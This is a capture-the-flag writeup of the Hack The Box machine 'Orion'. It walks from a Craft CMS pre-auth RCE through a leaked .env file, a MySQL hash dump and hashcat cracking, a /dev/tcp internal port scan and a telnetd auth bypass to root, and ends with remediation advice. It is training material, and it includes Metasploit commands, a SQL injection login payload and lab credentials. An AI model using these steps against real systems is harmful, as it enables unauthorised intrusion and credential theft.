# HTB Orion — Writeup

**Author:** pytha90ras
**Difficulty:** —
**Category:** Web (Craft CMS RCE) → Internal Network Pivot (Legacy Telnet Auth Bypass)

---

## TL;DR

A Discovering a hidden directory led to a Craft CMS admin panel running a version vulnerable to an unauthenticated pre-auth RCE (CVE-2025-32432). RCE dropped a plaintext `.env` file into my lap, which — while not the root password — pointed me to a MySQL root login and a user table I could dump and crack. From there, `adam`'s shell had nothing obvious to escalate with locally, but scanning the box's own view of its network turned up an internal-only Telnet service running a version vulnerable to a 2026 auth bypass CVE, which handed over root directly.

---

## Recon

Standard opening — `nmap` showed only **22** and **80** open. Nothing unusual yet.

Hitting port 80 redirected to `orion.htb`, so that went into `/etc/hosts`. The resulting site was a landing page — nothing that screamed "attack surface" at first glance, but there was a contact form in the bottom section asking for a username, email, and message. Tried a command injection attempt in it — I'd seen someone pull this off before via a syscall used for writing logs, so it seemed worth a shot even on what looked like a plain contact form. No luck.

First real lead I chased was the page source, then dev tools, which showed a `main.js` (179 lines). Went through it looking for anything — exposed endpoints, hardcoded logic, anything. Nothing panned out.

Since the front page wasn't going anywhere, I moved to directory brute-forcing (with subdomain fuzzing queued up as the next move if this came up empty):

```
admin                (Status: 302) [Size: 0] [--> http://orion.htb/admin/login]
assets               (Status: 301) [Size: 178] [--> http://orion.htb/assets/]
index                (Status: 200) [Size: 12272]
index.html           (Status: 200) [Size: 9689]
index.php            (Status: 200) [Size: 12272]
logout               (Status: 302) [Size: 0] [--> http://orion.htb/]
wp-admin             (Status: 418) [Size: 54217]
```

`/wp-admin` returning **418 (I'm a teapot)** was a first for me — turns out it's a status some admins configure to troll/deflect bot scanners. Not useful here, moved on.

`/admin` was the clear lead — a login form (username/email + password). Tried common creds and basic SQLi payloads:

```
{"loginName":"admin","password":"' OR 1=1 --","rememberMe":""}
```

Both returned `400` with `invalid_credentials`. No injection here — Craft's login endpoint clearly wasn't vulnerable to this class of bug.

---

## Foothold — Craft CMS Pre-Auth RCE (CVE-2025-32432)

The footer quietly gave away the stack: **Craft CMS 5.6.16**. A quick search turned up a public, actively-weaponized pre-auth RCE tracked as **CVE-2025-32432**, with a ready-made Metasploit module:

```
use exploit/linux/http/craftcms_preauth_rce_cve_2025_32432
set RHOST orion.htb
set RPORT 80
exploit
```

That landed a meterpreter session — no auth bypass needed, no SQLi needed, just an unpatched CMS.

---

## Post-Exploitation — Leaky `.env`

Poking around the current directory and the one above it turned up an `.env` file:

```
CRAFT_ENVIRONMENT=dev
CRAFT_SECURITY_KEY=RRS86F6i2JQKdC6kfEI7frVxA47WVMx8
CRAFT_DEV_MODE=true
CRAFT_ALLOW_ADMIN_CHANGES=true
CRAFT_DISALLOW_ROBOTS=true
CRAFT_DB_DRIVER=mysql
CRAFT_DB_SERVER=127.0.0.1
CRAFT_DB_PORT=3306
CRAFT_DB_DATABASE=orion
CRAFT_DB_USER=root
CRAFT_DB_PASSWORD=SuperSecureCraft123Pass!
```

The DB password wasn't reused as the box's root password (tried it, no luck — same for `adam`), but the `.env` also showed the DB user was `root`, so that's what I logged in with.

```
mysql -u root -p 3306
```

Dumped the `users` table and got `adam`'s bcrypt hash:

```
$2y$13$e9zuohgFZzGtbQalcn9Mz.5PJbjxobO0GMbXo8NHp3P/B42LUg0lS
```

Saced it in a file (hashkey) and cracked it with hashcat while continuing enumeration in parallel (mode 3200, cost factor 13 — slow, but rockyou got there):

```
hashcat -m 3200 -a 0 hashkey rockyou.txt
```

Result: `darkangel`. SSH'd in as `adam` — in.

---

## Privilege Escalation — Internal Telnet Auth Bypass (CVE-2026-24061)

`adam` had **no sudo rights**. Checked every file owned by the user and every SUID binary on the box — nothing usable:

```
find / -user adam 2>/dev/null | grep -v '/proc\|^/run\|^/sys'
find / -perm -4000 -type f 2>/dev/null
```

Network interfaces looked unremarkable — no bridged adapters. So I scanned what the box itself could reach on its LAN. That scan showed **22, 80, and 3306** as expected — but also **23**, which never appeared in the original external nmap scan. Internal-only Telnet.

#!/bin/bash
TARGET="127.0.0.1"
TIMEOUT=1

echo "Scanning $TARGET via /dev/tcp (1-65535)..."

for ((port=1; port<=65535; port++)); do
    # Run the connection test in a subshell with a hard timeout limit
    timeout "$TIMEOUT" bash -c "cat < /dev/null > /dev/tcp/$TARGET/$port" 2>/dev/null && echo "Port $port is OPEN"
done

echo "Scan complete."


```
telnet --version
# 2.7
```

That version turned out to be vulnerable to **CVE-2026-24061**, an auth bypass in GNU inetutils telnetd. Metasploit had a module (`exploit/linux/telnet/gnu_inetutils_auth_bypass`), but running it against the target completed without spawning a session — no shell.

Fell back to a public PoC instead: [`0p5cur/CVE-2026-24061-POC`](https://github.com/0p5cur/CVE-2026-24061-POC). Uploaded it to the box and ran it against `127.0.0.1` (the internal telnet service) — that returned a **root shell**.

**Orion — solved.** 🎤⬇️

---

## Attack Chain Diagram

```
[External Recon]
   Port scan (22, 80) → orion.htb vhost discovered
        │
        ▼
[Directory Enumeration]
   /admin login panel found (Craft CMS)
        │
        ▼
[Foothold]
   CVE-2025-32432 — Craft CMS unauthenticated pre-auth RCE
   (Metasploit module) → meterpreter session
        │
        ▼
[Credential Exposure]
   Plaintext .env file → MySQL root credentials
        │
        ▼
[Lateral Movement — Local]
   MySQL root login → dump `users` table
   → crack adam's bcrypt hash (rockyou) → SSH as adam
        │
        ▼
[Internal Recon]
   No sudo, no SUID leads → scan box's own LAN view
   → Telnet (23) found internally, absent from external scan
        │
        ▼
[Privilege Escalation]
   CVE-2026-24061 — GNU inetutils telnetd auth bypass
   (public PoC, MSF module didn't return a shell)
        │
        ▼
[ROOT]
```

---

## Attack Vectors Summary

| # | Vector | Type |
|---|--------|------|
| 1 | Outdated Craft CMS 5.6.16 — unauthenticated RCE (CVE-2025-32432) | Initial Access |
| 2 | Plaintext database credentials in an `.env` file reachable post-RCE | Sensitive Data Exposure |
| 3 | Weak, dictionary-crackable user password (`darkangel`) despite bcrypt | Weak Password Policy |
| 4 | Legacy Telnet service (v2.7) exposed on the internal network only, vulnerable to auth bypass (CVE-2026-24061) | Privilege Escalation / Internal Network Trust |

---

## Remediation — What I'd Do Differently as the Administrator

This is the part that actually matters for a real environment, not just a lab flag.

**1. Patch management with an actual SLA.**
Craft CMS was running with a known, publicly weaponized pre-auth RCE. This is the single biggest failure in the chain. Critical CVEs (especially ones with public Metasploit modules) need a patch window measured in hours/days, not months. Automated version/dependency scanning (vulnerability management tooling watching installed CMS/package versions) would have flagged this before it became exploitable in the wild.

**2. Secrets don't belong in flat files inside the app directory.**
The `.env` sitting there in cleartext, reachable the moment RCE landed, turned one bug into full database compromise. A secrets manager (Vault, cloud-native secret stores, or at minimum OS-level permissions restricting `.env` to the service account only, stored outside the webroot) limits how far one exploited service can reach.

**3. Enforce real password policy, independent of hashing strength.**
Cost-13 bcrypt was a reasonable choice, but a dictionary word undid it instantly. Minimum entropy requirements and breach-list checks (e.g., HIBP k-anonymity API) at account creation/password-change time would stop this class of crack regardless of hash cost.

**4. Kill legacy protocols — internal network or not.**
This is the finding I'd push hardest in any real report. Telnet has no legitimate reason to be running in 2026. "It's internal-only" is precisely the assumption attackers rely on once they have any foothold. Internal services need the same patching and protocol-modernization discipline as anything internet-facing — SSH exists for a reason.

**5. Segment the network so one compromised host isn't a master key.**
The entire second half of this chain only worked because `adam`'s shell could freely reach every other service on the internal LAN. Internal firewalling / network segmentation between the web tier and any management-plane services (even Telnet, even MySQL) would have stopped lateral movement here even if the outdated protocol had to stay for legacy reasons.

**Internal does not mean safe — every step of the privilege escalation depended on that single, unexamined assumption.**
